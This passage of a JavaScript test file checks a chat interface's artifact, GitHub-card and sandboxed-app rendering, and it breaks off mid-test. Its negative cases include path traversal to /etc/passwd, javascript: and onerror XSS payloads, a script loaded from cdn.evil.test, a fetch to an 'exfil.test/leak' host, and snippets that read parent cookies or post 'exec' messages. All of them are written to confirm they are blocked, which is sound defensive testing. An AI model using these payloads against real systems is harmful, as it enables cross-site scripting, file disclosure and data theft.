import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';

import {
  isSafeApiUrl,
  isSafeHttpUrl,
  isRawHostPath,
  classifyArtifactMime,
  formatByteSize,
  normalizeArtifactRecord,
  renderPreview,
  createArtifactPreview,
  createRichArtifactPreview,
} from '../../../web/shared/workshop/artifacts.js';

import {
  renderArtifactCard,
  renderGithubCard,
  renderAppArtifact,
  bindArtifactActions,
  evaluateAppCompatibility,
  buildSandboxedAppDoc,
  resolveScopedRef,
  renderArtifactPlainText,
  renderGithubPlainText,
  renderAppPlainText,
} from '../../../web/shared/genui/artifacts/index.js';

/* ---------- Minimal DOM harness for delegated interaction tests ---------- */

class MockElement {
  constructor(tag, attrs = {}, parent = null, ownerDocument = null) {
    this.tagName = tag.toUpperCase();
    this.attrs = new Map();
    for (const [k, v] of Object.entries(attrs)) {
      if (v !== undefined && v !== null) this.attrs.set(k.toLowerCase(), String(v));
    }
    this.parentElement = parent;
    this.ownerDocument = ownerDocument;
    this.children = [];
    this.listeners = new Map();
    this.hidden = this.attrs.has('hidden');
    this.disabled = this.attrs.has('disabled');
    this.textContent = '';
    this.value = '';
    this.style = {};
    this.clicked = false;
    this.focused = false;
    this.contentWindow = null;
    this._innerHTML = '';
    this.classList = {
      add: cls => {
        const set = new Set((this.attrs.get('class') || '').split(/\s+/).filter(Boolean));
        set.add(cls);
        this.attrs.set('class', [...set].join(' '));
      },
      remove: cls => {
        const set = new Set((this.attrs.get('class') || '').split(/\s+/).filter(Boolean));
        set.delete(cls);
        this.attrs.set('class', [...set].join(' '));
      },
      contains: cls => (this.attrs.get('class') || '').split(/\s+/).includes(cls),
    };
  }

  get innerHTML() { return this._innerHTML; }
  set innerHTML(val) {
    this._innerHTML = String(val ?? '');
    this.children = parseHtmlTree(this._innerHTML, this, this.ownerDocument);
  }

  getAttribute(name) {
    const key = name.toLowerCase();
    return this.attrs.has(key) ? this.attrs.get(key) : null;
  }
  setAttribute(name, val) {
    const key = name.toLowerCase();
    this.attrs.set(key, String(val));
    if (key === 'hidden') this.hidden = true;
    if (key === 'disabled') this.disabled = true;
  }
  hasAttribute(name) { return this.attrs.has(name.toLowerCase()); }
  removeAttribute(name) {
    const key = name.toLowerCase();
    this.attrs.delete(key);
    if (key === 'hidden') this.hidden = false;
    if (key === 'disabled') this.disabled = false;
  }

  matches(selector) {
    return selector.split(',').map(s => s.trim()).some(part => {
      let rest = part;
      const tagMatch = rest.match(/^([a-zA-Z][\w-]*)/);
      if (tagMatch) {
        if (this.tagName !== tagMatch[1].toUpperCase()) return false;
        rest = rest.slice(tagMatch[0].length);
      }
      const idMatches = [...rest.matchAll(/#([a-zA-Z0-9_-]+)/g)];
      for (const m of idMatches) {
        if (this.getAttribute('id') !== m[1]) return false;
      }
      const clsMatches = [...rest.matchAll(/\.([a-zA-Z0-9_-]+)/g)];
      for (const m of clsMatches) {
        if (!this.classList.contains(m[1])) return false;
      }
      const attrMatches = [...rest.matchAll(/\[([a-zA-Z0-9_-]+)(?:=["']?([^"'\]]*)["']?)?\]/g)];
      for (const m of attrMatches) {
        const [, attr, expected] = m;
        if (!this.hasAttribute(attr)) return false;
        if (expected !== undefined && this.getAttribute(attr) !== expected) return false;
      }
      return true;
    });
  }

  closest(selector) {
    let cur = this;
    while (cur) {
      if (cur.matches(selector)) return cur;
      cur = cur.parentElement;
    }
    return null;
  }

  querySelectorAll(selector) {
    const out = [];
    const walk = node => {
      for (const child of node.children) {
        if (child.matches(selector)) out.push(child);
        walk(child);
      }
    };
    walk(this);
    return out;
  }

  querySelector(selector) { return this.querySelectorAll(selector)[0] || null; }

  addEventListener(type, fn) {
    if (!this.listeners.has(type)) this.listeners.set(type, new Set());
    this.listeners.get(type).add(fn);
  }
  removeEventListener(type, fn) {
    this.listeners.get(type)?.delete(fn);
  }
  dispatchEvent(event) {
    if (!event.target) {
      try { Object.defineProperty(event, 'target', { value: this, configurable: true }); } catch {}
    }
    let cur = this;
    while (cur) {
      for (const fn of [...(cur.listeners.get(event.type) || [])]) fn(event);
      if (!event.bubbles) break;
      cur = cur.parentElement;
    }
    return true;
  }
  click() {
    this.clicked = true;
    if (this.tagName === 'A') this.ownerDocument?.createdAnchors?.push?.(this);
    this.dispatchEvent({ type: 'click', bubbles: true, target: this, preventDefault() {} });
  }
  focus() { this.focused = true; }
}

function decodeEntities(str) {
  return str
    .replace(/&quot;/g, '"')
    .replace(/&#39;/g, "'")
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .replace(/&amp;/g, '&');
}

function parseAttrs(raw) {
  const attrs = {};
  const re = /([a-zA-Z_:][\w:.-]*)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+)))?/g;
  let m;
  while ((m = re.exec(raw))) {
    const val = m[2] ?? m[3] ?? m[4] ?? '';
    attrs[m[1]] = decodeEntities(val);
  }
  return attrs;
}

const VOID_TAGS = new Set(['img', 'br', 'hr', 'input', 'meta', 'link', 'area', 'base', 'col', 'embed', 'source', 'track', 'wbr']);

function parseHtmlTree(html, rootParent, ownerDocument) {
  const stack = [rootParent];
  const rootChildren = [];
  const tokenRe = /<\/?([a-zA-Z][\w-]*)([^>]*)>|([^<]+)/g;
  let m;
  while ((m = tokenRe.exec(html))) {
    if (m[3] !== undefined) {
      const top = stack[stack.length - 1];
      if (top && top !== rootParent) top.textContent += decodeEntities(m[3]);
      continue;
    }
    const rawTag = m[0];
    const tag = m[1].toLowerCase();
    const isClose = rawTag.startsWith('</');
    const isSelf = rawTag.endsWith('/>') || VOID_TAGS.has(tag);
    if (isClose) {
      for (let i = stack.length - 1; i > 0; i--) {
        if (stack[i].tagName === tag.toUpperCase()) {
          stack.length = i;
          break;
        }
      }
      continue;
    }
    const parent = stack[stack.length - 1];
    const el = new MockElement(tag, parseAttrs(m[2] || ''), parent, ownerDocument);
    if (parent === rootParent) rootChildren.push(el);
    else parent.children.push(el);
    if (!isSelf) stack.push(el);
  }
  return rootChildren;
}

function createMockDom(lang = 'zh-CN') {
  const winListeners = new Map();
  const win = {
    CustomEvent: globalThis.CustomEvent || class CustomEvent {
      constructor(type, init = {}) { this.type = type; this.bubbles = !!init.bubbles; this.detail = init.detail; }
    },
    Event: globalThis.Event || class Event {
      constructor(type, init = {}) { this.type = type; this.bubbles = !!init.bubbles; }
    },
    addEventListener(type, fn) {
      if (!winListeners.has(type)) winListeners.set(type, new Set());
      winListeners.get(type).add(fn);
    },
    removeEventListener(type, fn) {
      winListeners.get(type)?.delete(fn);
    },
    dispatchMessage(event) {
      for (const fn of [...(winListeners.get('message') || [])]) fn(event);
    },
  };
  const createdAnchors = [];
  const doc = {
    documentElement: { lang },
    defaultView: win,
    createdAnchors,
    composer: null,
    createElement(tag) {
      return new MockElement(tag, {}, null, doc);
    },
    querySelector(sel) {
      if (doc.composer && sel.includes('#input')) return doc.composer;
      return root.querySelector(sel);
    },
  };
  const root = new MockElement('div', { id: 'root' }, null, doc);
  return { doc, win, root, createdAnchors };
}

function withMockObjectUrls(fn) {
  const created = [];
  const revoked = [];
  const origCreate = URL.createObjectURL;
  const origRevoke = URL.revokeObjectURL;
  URL.createObjectURL = blob => {
    const u = `blob:mock/${created.length + 1}`;
    created.push({ url: u, type: blob?.type, size: blob?.size });
    return u;
  };
  URL.revokeObjectURL = u => { revoked.push(u); };
  const restore = () => {
    URL.createObjectURL = origCreate;
    URL.revokeObjectURL = origRevoke;
  };
  try {
    const res = fn({ created, revoked });
    if (res && typeof res.then === 'function') {
      return res.finally(restore);
    }
    restore();
    return res;
  } catch (err) {
    restore();
    throw err;
  }
}

/* ---------- 1. Shared Workshop Artifact Helpers ---------- */

test('W09 workshop helpers: URL/host-path validation, MIME classification, and honest byte formatting', () => {
  assert.equal(isSafeApiUrl('/api/materials/123'), true);
  assert.equal(isSafeApiUrl('/api/features/workshop_deliver/preview?id=1'), true);
  assert.equal(isSafeApiUrl('/api/../etc/passwd'), false);
  assert.equal(isSafeApiUrl('/api/\\evil'), false);
  assert.equal(isSafeApiUrl('//evil.com/api/1'), false);
  assert.equal(isSafeApiUrl('javascript:alert(1)'), false);
  assert.equal(isSafeApiUrl('https://example.com/file.pdf'), false);

  assert.equal(isSafeHttpUrl('https://github.com/org/repo/pull/42'), true);
  assert.equal(isSafeHttpUrl('http://localhost:8080/repo'), true);
  assert.equal(isSafeHttpUrl('javascript:alert(1)'), false);
  assert.equal(isSafeHttpUrl('file:///Users/alice/secret.txt'), false);
  assert.equal(isSafeHttpUrl('/Users/alice/secret.txt'), false);

  assert.equal(isRawHostPath('/Users/alice/report.pdf'), true);
  assert.equal(isRawHostPath('C:\\Users\\alice\\report.pdf'), true);
  assert.equal(isRawHostPath('~/Documents/secret.md'), true);
  assert.equal(isRawHostPath('file:///etc/passwd'), true);
  assert.equal(isRawHostPath('report.pdf'), false);

  assert.deepEqual(classifyArtifactMime('application/pdf').category, 'pdf');
  assert.deepEqual(classifyArtifactMime('image/png').category, 'image');
  assert.deepEqual(classifyArtifactMime('application/json').category, 'json');
  assert.deepEqual(classifyArtifactMime('text/html; charset=utf-8').category, 'html');
  assert.deepEqual(classifyArtifactMime('text/javascript').category, 'code');
  assert.deepEqual(classifyArtifactMime('text/plain').category, 'text');
  assert.deepEqual(classifyArtifactMime('application/zip'), { category: 'binary', badge: 'FILE', previewable: false, mime: 'application/zip' });
  assert.deepEqual(classifyArtifactMime(null), { category: 'binary', badge: 'FILE', previewable: false, mime: null });

  assert.equal(formatByteSize(0), '0 B');
  assert.equal(formatByteSize(512), '512 B');
  assert.equal(formatByteSize(1536), '1.5 KB');
  assert.equal(formatByteSize(2 * 1024 * 1024), '2.0 MB');
  assert.equal(formatByteSize(null), null);
  assert.equal(formatByteSize(undefined), null);
  assert.equal(formatByteSize(-1), null);
  assert.equal(formatByteSize('not-a-number'), null);
});

test('W09 workshop createArtifactPreview & createRichArtifactPreview support text, code, JSON, HTML, image, PDF, binary and reject tampered lengths', () => {
  const refText = { original_name: 'notes.txt', mime: 'text/plain', sha256: 'a'.repeat(64) };
  assert.match(renderPreview({ material_ref: refText, content_base64: btoa('<script>alert(1)</script>'), bytes: 25 }), /&lt;script&gt;/);

  // Length mismatch must fail closed
  assert.throws(() => createRichArtifactPreview({
    material_ref: refText,
    content_base64: btoa('hello'),
    bytes: 99,
  }), /原件长度不匹配|Original length mismatch/);

  // JSON pretty formatting + XSS escaping
  const jsonPrev = createRichArtifactPreview({
    name: 'config.json',
    mime: 'application/json',
    content_base64: btoa('{"k":"<b>v</b>","n":1}'),
    bytes: 22,
  });
  assert.equal(jsonPrev.category, 'json');
  assert.match(jsonPrev.html, /&lt;b&gt;v&lt;\/b&gt;/);
  assert.match(jsonPrev.html, /\n  &quot;k&quot;:/);

  // HTML preview: escaped source by default; strict sandbox when sandboxHtml: true
  const htmlRaw = '<meta http-equiv="Content-Security-Policy" content="default-src *"><h1>Hi</h1>';
  const htmlSource = createRichArtifactPreview({
    name: 'page.html',
    mime: 'text/html',
    content_base64: btoa(htmlRaw),
    bytes: htmlRaw.length,
  });
  assert.equal(htmlSource.category, 'html');
  assert.match(htmlSource.html, /&lt;h1&gt;Hi&lt;\/h1&gt;/);
  assert.doesNotMatch(htmlSource.html, /<iframe/);

  const htmlSandboxed = createRichArtifactPreview({
    name: 'page.html',
    mime: 'text/html',
    content_base64: btoa(htmlRaw),
    bytes: htmlRaw.length,
  }, { sandboxHtml: true });
  assert.match(htmlSandboxed.html, /<iframe[^>]+sandbox="allow-scripts"[^>]+referrerpolicy="no-referrer"/);
  assert.match(htmlSandboxed.html, /default-src &#39;none&#39;/);
  assert.doesNotMatch(htmlSandboxed.html, /default-src \*/);

  // PDF & Image & Binary via Blob object URLs with dispose()
  withMockObjectUrls(({ created, revoked }) => {
    const pdfBytes = '%PDF-1.4\n%';
    const pdfPrev = createArtifactPreview({
      material_ref: { original_name: 'spec.pdf', mime: 'application/pdf', sha256: 'b'.repeat(64) },
      content_base64: btoa(pdfBytes),
      bytes: pdfBytes.length,
    });
    assert.match(pdfPrev.html, /<iframe[^>]+class="gu-art-pdf-frame"[^>]+referrerpolicy="no-referrer"/);
    assert.match(pdfPrev.html, /download="spec\.pdf"/);
    assert.equal(created.length, 1);
    assert.equal(created[0].type, 'application/pdf');
    pdfPrev.dispose();
    assert.deepEqual(revoked, ['blob:mock/1']);

    const richImg = createRichArtifactPreview({
      name: 'chart.png',
      mime: 'image/png',
      content_base64: btoa('PNGDATA'),
      bytes: 7,
    });
    assert.equal(richImg.category, 'image');
    assert.match(richImg.html, /<img class="gu-art-img" src="blob:mock\/2"/);
    richImg.dispose();
    assert.equal(revoked.length, 2);

    const richBin = createRichArtifactPreview({
      name: 'archive.zip',
      mime: 'application/zip',
      content_base64: btoa('PK\x03\x04'),
      bytes: 4,
    });
    assert.equal(richBin.category, 'binary');
    assert.match(richBin.html, /download="archive\.zip"/);
    assert.doesNotMatch(richBin.html, /<iframe|<img/);
    richBin.dispose();
    assert.equal(revoked.length, 3);
  });
});

/* ---------- 2. Normal Chat Artifact Card & Honesty Invariants ---------- */

test('W09 renderArtifactCard: promotes authorized MaterialRef, ResultCapsule, and scoped ref to normal chat with real metadata', () => {
  const materialRef = {
    source_ref: { provider: 'workshop', id: 'mat-1' },
    revision: 3,
    sha256: 'deadbeef'.repeat(8),
    mime: 'application/json',
    original_name: 'metrics.json',
    blob_ref: 'blob:1',
    bytes: 2048,
  };
  const html = renderArtifactCard(
    {
      material_ref: materialRef,
      material_id: 'mat_001',
      status: 'bound',
      preview_url: '/api/materials/mat_001/original',
    },
    { identity: { session_id: 's1', message_id: 'm1' } },
  );
  assert.match(html, /data-artifact-verified="true"/);
  assert.match(html, /metrics\.json/);
  assert.match(html, /application\/json/);
  assert.match(html, /2\.0 KB/);
  assert.match(html, /r3/);
  assert.match(html, /data-art-act="preview"/);
  assert.match(html, /data-art-act="download"/);
  assert.match(html, /data-art-act="continue"/);

  // ResultCapsule promotion
  const capsuleBody = '{"summary":"verified","count":4}';
  const capsuleHtml = renderArtifactCard({
    name: 'dispatch-result.json',
    mime: 'application/json',
    version: 'v1',
    result_capsule: {
      result_ref: 'artifact://capsule/42',
      body: capsuleBody,
      sha256: 'c'.repeat(64),
    },
  });
  assert.match(capsuleHtml, /data-artifact-verified="true"/);
  assert.match(capsuleHtml, /data-authority-reason="result_capsule"/);
  assert.match(capsuleHtml, /dispatch-result\.json/);
  assert.match(capsuleHtml, new RegExp(`${capsuleBody.length} B`));
  assert.match(capsuleHtml, /v1/);

  // Scoped ref via ctx.resolveRef
  const scopedHtml = renderArtifactCard(
    { ref: 'evd:112233445566', name: 'report.pdf', mime: 'application/pdf', version: 'v2' },
    {
      identity: { session_id: 's1', message_id: 'm9' },
      resolveRef: ref => (ref === 'evd:112233445566'
        ? { session_id: 's1', status: 'active', preview_url: '/api/materials/evd-1', mime: 'application/pdf', bytes: 102400 }
        : null),
    },
  );
  assert.match(scopedHtml, /data-artifact-verified="true"/);
  assert.match(scopedHtml, /100 KB/);
  assert.match(scopedHtml, /href="\/api\/materials\/evd-1"/);
});

test('W09 renderArtifactCard Honesty: NEVER fakes generation from bare filename, raw host path, unsafe URL, or cross-scope ref; unknown bytes stay UNKNOWN', () => {
  // 1. Bare filename without producer binding -> UNVERIFIED, no fake preview/download, unknown bytes stay UNKNOWN
  const bare = renderArtifactCard({ name: 'quarterly-report.pdf', status: 'ready' });
  assert.match(bare, /data-artifact-verified="false"/);
  assert.match(bare, /data-authority-reason="missing_binding"/);
  assert.match(bare, /data-tone="unverified"/);
  assert.match(bare, />UNKNOWN</);
  assert.doesNotMatch(bare, /0 B/);
  assert.doesNotMatch(bare, /data-art-act="preview"/);
  assert.doesNotMatch(bare, /data-art-act="download"/);
  assert.doesNotMatch(bare, /data-art-act="continue"/);

  // 2. Raw host path -> blocked & unverified, host path never placed in href or data-artifact-name
  const hostPath = renderArtifactCard({
    name: '/Users/alice/private/payroll.xlsx',
    preview_url: 'file:///Users/alice/private/payroll.xlsx',
  });
  assert.match(hostPath, /data-artifact-verified="false"/);
  assert.match(hostPath, /data-authority-reason="raw_host_path_rejected"/);
  assert.doesNotMatch(hostPath, /\/Users\/alice\/private\/payroll\.xlsx/);
  assert.doesNotMatch(hostPath, /file:\/\//);

  // 3. Cross-scope / unresolved ref overrides even a declared preview_url
  const crossScope = renderArtifactCard(
    { ref: 'evd:other0000000', name: 'leak.txt', preview_url: '/api/materials/leak' },
    {
      identity: { session_id: 'session-A' },
      resolveRef: () => ({ session_id: 'session-B', status: 'active', preview_url: '/api/materials/leak' }),
    },
  );
  assert.match(crossScope, /data-artifact-verified="false"/);
  assert.match(crossScope, /data-authority-reason="unverified_ref"/);
  assert.doesNotMatch(crossScope, /href="\/api\/materials\/leak"/);

  // 4. Javascript / XSS URL rejected and all strings escaped
  const xss = renderArtifactCard({
    name: '<img src=x onerror=alert(1)>',
    preview_url: 'javascript:alert(1)',
  });
  assert.match(xss, /data-artifact-verified="false"/);
  assert.match(xss, /&lt;img src=x onerror=alert\(1\)&gt;/);
  assert.doesNotMatch(xss, /javascript:alert/);

  // 5. Unsupported binary with verified material_ref: download enabled, preview disabled, honest notice
  const bin = renderArtifactCard({
    material_ref: { original_name: 'slides.pptx', mime: 'application/vnd.openxmlformats-officedocument.presentationml.presentation', sha256: 'd'.repeat(64) },
    download_url: '/api/materials/slides',
    bytes: 54000,
  });
  assert.match(bin, /data-artifact-verified="true"/);
  assert.match(bin, /data-art-binary-note/);
  assert.match(bin, /data-art-act="preview"[^>]*disabled/);
  assert.match(bin, /data-art-act="download"[^>]*href="\/api\/materials\/slides"/);

  // 6. Plain-text fallback
  assert.match(renderArtifactPlainText({ name: 'report.pdf' }), /\[Artifact\] report\.pdf \(UNKNOWN, UNKNOWN, unverified\)/);
});

/* ---------- 3. GitHub Structured Cards (repo / pr / check / issue) ---------- */

test('W09 renderGithubCard: renders repo/pr/check/issue with fixed source_ref, image_ref screenshot, branch, checks, and clean unverified fallback', () => {
  const ctx = {
    identity: { session_id: 's1', message_id: 'm2' },
    resolveRef: ref => {
      if (ref === 'src:aabbccddeeff') {
        return {
          session_id: 's1',
          status: 'active',
          source_url: 'https://github.com/acme/mimi/pull/128',
          title: 'Canonical PR #128',
        };
      }
      if (ref === 'img:112233445566') {
        return {
          session_id: 's1',
          status: 'active',
          image_url: 'https://cdn.example.test/pr128-full.png',
          thumbnail_url: 'https://cdn.example.test/pr128-thumb.png',
          alt: 'PR diff screenshot',
          caption: 'CI green on PR #128',
          source_ref: 'src:aabbccddeeff',
          source_url: 'https://github.com/acme/mimi/pull/128',
        };
      }
      if (ref === 'img:deadbeef0000') {
        return {
          session_id: 's1',
          status: 'remote_unavailable',
          image_url: 'https://broken.example.test/old.png',
        };
      }
      return null;
    },
  };

  // Verified PR card with checks & screenshot
  const prHtml = renderGithubCard({
    kind: 'pr',
    title: 'Add VNext16 artifact leaf',
    repo: 'acme/mimi',
    number: '128',
    status: 'open',
    branch: 'feat/w09-artifacts',
    base_branch: 'main',
    sha: 'abcdef1234567890',
    url: 'https://spoofed.example.test/ignored',
    source_ref: 'src:aabbccddeeff',
    image_ref: 'img:112233445566',
    summary: 'Adds chat artifacts, GitHub cards, and strict App sandbox.',
    checks: [
      { name: 'unit-tests', status: 'passed', url: 'https://github.com/acme/mimi/runs/1' },
      { name: 'lint', status: 'failed' },
    ],
  }, ctx);

  assert.match(prHtml, /data-gh-kind="pr"/);
  assert.match(prHtml, /data-source-verified="true"/);
  assert.match(prHtml, /data-source-ref="src:aabbccddeeff"/);
  assert.match(prHtml, /data-image-ref="img:112233445566"/);
  assert.match(prHtml, /data-image-verified="true"/);
  // Canonical bound source_url overrides model-declared URL
  assert.match(prHtml, /href="https:\/\/github\.com\/acme\/mimi\/pull\/128"/);
  assert.doesNotMatch(prHtml, /spoofed\.example\.test/);
  assert.match(prHtml, /acme\/mimi#128/);
  assert.match(prHtml, /feat\/w09-artifacts → main/);
  assert.match(prHtml, /unit-tests/);
  assert.match(prHtml, /lint/);
  assert.match(prHtml, /<img src="https:\/\/cdn\.example\.test\/pr128-thumb\.png"/);

  // Repo, Check, Issue kinds
  for (const kind of ['repo', 'check', 'issue']) {
    const html = renderGithubCard({ kind, title: `Item ${kind}`, repo: 'acme/mimi', status: kind === 'check' ? 'running' : 'closed' }, ctx);
    assert.match(html, new RegExp(`data-gh-kind="${kind}"`));
  }

  // Unverified source_ref & remote_unavailable image_ref -> clean fallback, retains refs, never swaps image
  const fallbackHtml = renderGithubCard({
    kind: 'check',
    title: 'CI Build <script>',
    repo: 'acme/mimi',
    status: 'failed',
    url: 'javascript:alert(1)',
    source_ref: 'src:unknown00000',
    image_ref: 'img:deadbeef0000',
  }, ctx);
  assert.match(fallbackHtml, /data-source-verified="false"/);
  assert.match(fallbackHtml, /data-source-ref="src:unknown00000"/);
  assert.match(fallbackHtml, /data-image-ref="img:deadbeef0000"/);
  assert.match(fallbackHtml, /data-image-verified="false"/);
  assert.match(fallbackHtml, /data-gh-unverified-note/);
  assert.match(fallbackHtml, /&lt;script&gt;/);
  assert.doesNotMatch(fallbackHtml, /javascript:alert/);
  assert.doesNotMatch(fallbackHtml, /<img /);
  assert.doesNotMatch(fallbackHtml, /broken\.example\.test/);

  assert.match(renderGithubPlainText({ kind: 'pr', title: 'Fix', repo: 'a/b', number: '9', branch: 'dev', status: 'open', source_ref: 'src:1234567890ab' }), /\[GitHub:pr\] Fix · a\/b#9 · branch:dev · status:open · ref:src:1234567890ab/);
});

/* ---------- 4. App Artifact Sandbox & Out-of-Scope Project Guard ---------- */

test('W09 renderAppArtifact: renders compatible static HTML/CSS/JS inside strict sandbox="allow-scripts" referrerpolicy="no-referrer"', () => {
  const html = renderAppArtifact({
    title: 'Loan Calculator',
    height: 260,
    html: '<main><h1 id="out">0</h1><button id="go">Calc</button></main>',
    css: 'main { padding: 12px; }',
    js: 'document.getElementById("go").addEventListener("click", () => { document.getElementById("out").textContent = "42"; });',
  });

  assert.match(html, /data-app-runnable="true"/);
  assert.match(html, /<iframe class="gu-app gu-art-app-frame"[^>]+sandbox="allow-scripts"[^>]+referrerpolicy="no-referrer"/);
  assert.match(html, /style="height:260px"/);
  assert.match(html, /default-src &#39;none&#39;; style-src &#39;unsafe-inline&#39;; script-src &#39;unsafe-inline&#39;; img-src data:; font-src data:/);
  assert.doesNotMatch(html, /allow-same-origin|allow-top-navigation|allow-forms|allow-popups/);

  // Streaming / failed gate must not launch iframe
  const waiting = renderAppArtifact({ title: 'Calc', html: '<p>hi</p>', status: 'streaming' });
  assert.match(waiting, /data-app-runnable="pending"/);
  assert.doesNotMatch(waiting, /<iframe/);

  const failed = renderAppArtifact({ title: 'Calc', html: '<p>hi</p>', status: 'failed' });
  assert.match(failed, /data-app-runnable="pending"/);
  assert.doesNotMatch(failed, /<iframe/);

  // Full HTML document with competing CSP is re-wrapped under our immutable CSP
  const docHtml = buildSandboxedAppDoc({
    html: '<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src *"><style>body{color:blue}</style></head><body><p>ok</p></body></html>',
  });
  assert.match(docHtml, /default-src 'none'/);
  assert.doesNotMatch(docHtml, /default-src \*/);
  assert.match(docHtml, /<p>ok<\/p>/);
});

test('W09 renderAppArtifact: refuses out-of-scope heavy dependency projects and unsafe network/bridge bundles without claiming runnable support', () => {
  // 1. Heavy Next.js / React repository -> summary-only card, zero iframe
  const repoProject = {
    title: 'acme/fullstack-dashboard',
    kind: 'repo',
    framework: 'Next.js',
    runtime: 'node',
    requires_build: true,
    dependencies: ['next', 'react', 'prisma'],
    files: ['package.json', 'src/app/page.tsx', 'Dockerfile'],
    url: 'https://github.com/acme/fullstack-dashboard',
    download_url: '/api/materials/dashboard-zip',
    source_ref: 'src:1234567890ab',
    summary: 'Full-stack dashboard with PostgreSQL backend.',
  };
  const compat = evaluateAppCompatibility(repoProject);
  assert.equal(compat.runnable, false);
  assert.equal(compat.reason_code, 'OUT_OF_SCOPE_PROJECT');

  const summaryHtml = renderAppArtifact(repoProject);
  assert.match(summaryHtml, /data-app-runnable="false"/);
  assert.match(summaryHtml, /data-app-reason="OUT_OF_SCOPE_PROJECT"/);
  assert.match(summaryHtml, /data-app-unsupported-note/);
  assert.match(summaryHtml, /href="https:\/\/github\.com\/acme\/fullstack-dashboard"/);
  assert.match(summaryHtml, /href="\/api\/materials\/dashboard-zip"/);
  assert.match(summaryHtml, /Full-stack dashboard with PostgreSQL backend/);
  assert.doesNotMatch(summaryHtml, /<iframe/);
  assert.match(renderAppPlainText(repoProject), /\[App:仅摘要\] acme\/fullstack-dashboard/);

  // 2. External network script / fetch attempt -> blocked
  const netBundle = renderAppArtifact({
    title: 'External CDN App',
    html: '<script src="https://cdn.evil.test/bundle.js"></script><div id="x"></div>',
  });
  assert.match(netBundle, /data-app-runnable="false"/);
  assert.match(netBundle, /data-app-reason="EXTERNAL_NETWORK_FORBIDDEN"/);
  assert.doesNotMatch(netBundle, /<iframe/);

  const fetchBundle = evaluateAppCompatibility({
    html: '<button id="b">Go</button>',
    js: 'fetch("https://exfil.test/leak")',
  });
  assert.equal(fetchBundle.runnable, false);
  assert.equal(fetchBundle.reason_code, 'EXTERNAL_NETWORK_FORBIDDEN');

  // 3. Host bridge bypass attempt -> blocked
  for (const snippet of [
    'window.parent.document.cookie',
    'webkit.messageHandlers.mimi.postMessage({})',
    'parent.postMessage({tool:"exec"}, "*")',
    'window.top.location = "https://evil.test"',
  ]) {
    const res = evaluateAppCompatibility({ html: '<p>x</p>', js: snippet });
    assert.equal(res.runnable, false);
    assert.equal(res.reason_code, 'HOST_BRIDGE_FORBIDDEN');
  }
});

/* ---------- 5. Interactive Binding: Preview, Download, Continue Processing, GitHub & App Actions ---------- */

test('W09 bindArtifactActions: preview toggle, async workshop fetch, blob download, continue-processing via existing composer/turn hook, GitHub refs, and App resize/collapse', async () => {
  await withMockObjectUrls(async ({ created, revoked }) => {
    const { doc, win, root, createdAnchors } = createMockDom('en-US');
    const composer = doc.createElement('textarea');
    composer.setAttribute('id', 'input');
    doc.composer = composer;

    const emitted = [];
    const domEvents = [];
    for (const evtName of ['mimi:artifact-preview', 'mimi:artifact-download', 'mimi:evidence-followup', 'mimi:sources-open', 'mimi:media-open']) {
      root.addEventListener(evtName, ev => domEvents.push({ type: evtName, detail: ev.detail }));
    }

    const httpCalls = [];
    const workshopMat = {
      original_name: 'diagram.png',
      mime: 'image/png',
      sha256: 'e'.repeat(64),
      revision: 2,
      blob_ref: 'blob:img2',
    };

    const capsuleHtml = renderArtifactCard(
      {
        ref: 'evd:abcdef123456',
        name: 'analysis.json',
        mime: 'application/json',
        version: 'v2',
        result_capsule: { result_ref: 'artifact://capsule/9', body: '{"score":98}', sha256: 'f'.repeat(64) },
      },
      { doc, identity: { session_id: 'sess-1', message_id: 'msg-7' } },
    );

    const workshopCardHtml = renderArtifactCard(
      {
        task_id: 'task-42',
        material_ref: workshopMat,
        status: 'bound',
      },
      { doc, identity: { session_id: 'sess-1', message_id: 'msg-7' } },
    );

    const githubHtml = renderGithubCard(
      {
        kind: 'pr',
        title: 'PR #77',
        repo: 'acme/mimi',
        number: '77',
        status: 'open',
        source_ref: 'src:998877665544',
        image_ref: 'img:554433221100',
      },
      {
        doc,
        identity: { session_id: 'sess-1', message_id: 'msg-7' },
        resolveRef: ref => {
          if (ref === 'src:998877665544') return { session_id: 'sess-1', status: 'active', source_url: 'https://github.com/acme/mimi/pull/77' };
          if (ref === 'img:554433221100') return { session_id: 'sess-1', status: 'active', image_url: 'https://cdn.example.test/77.png', thumbnail_url: 'https://cdn.example.test/77-t.png' };
          return null;
        },
      },
    );

    const appHtml = renderAppArtifact(
      { title: 'Counter', html: '<p>1</p>', js: 'const x = 1;' },
      { doc, identity: { session_id: 'sess-1', message_id: 'msg-7' } },
    );

    root.innerHTML = capsuleHtml + workshopCardHtml + githubHtml + appHtml;

    const dispose = bindArtifactActions(root, {
      doc,
      identity: { session_id: 'sess-1', message_id: 'msg-7' },
      emit: (name, detail) => emitted.push({ name, detail }),
      http: async (url, options) => {
        httpCalls.push({ url, options });
        return { material_ref: workshopMat, content_base64: btoa('PNG_RAW'), bytes: 7 };
      },
    });

    const cards = root.querySelectorAll('[data-gu-artifact]');
    assert.equal(cards.length, 2);

    // 1. Preview ResultCapsule JSON inline + toggle collapse
    const capPreviewBtn = cards[0].querySelector('[data-art-act="preview"]');
    capPreviewBtn.click();
    await new Promise(r => setTimeout(r, 0));
    const capSlot = cards[0].querySelector('[data-art-preview-slot]');
    assert.equal(capSlot.hidden, false);
    assert.match(capSlot.innerHTML, /&quot;score&quot;: 98/);
    assert.match(capSlot.querySelector('code').textContent, /"score": 98/);
    assert.equal(capPreviewBtn.getAttribute('aria-expanded'), 'true');
    assert.ok(emitted.some(x => x.name === 'mimi:artifact-preview' && x.detail.category === 'json'));

    capPreviewBtn.click();
    await new Promise(r => setTimeout(r, 0));
    assert.equal(capSlot.hidden, true);
    assert.equal(capPreviewBtn.getAttribute('aria-expanded'), 'false');

    // 2. Download ResultCapsule original via Blob URL
    const capDownloadBtn = cards[0].querySelector('[data-art-act="download"]');
    capDownloadBtn.click();
    await new Promise(r => setTimeout(r, 0));
    assert.equal(createdAnchors.length, 1);
    assert.equal(createdAnchors[0].download, 'analysis.json');
    assert.ok(emitted.some(x => x.name === 'mimi:artifact-download' && x.detail.name === 'analysis.json'));

    // 3. Continue processing -> dispatches mimi:evidence-followup and fills existing composer without inventing a new HTTP API
    const beforeHttpCount = httpCalls.length;
    const capContinueBtn = cards[0].querySelector('[data-art-act="continue"]');
    capContinueBtn.click();
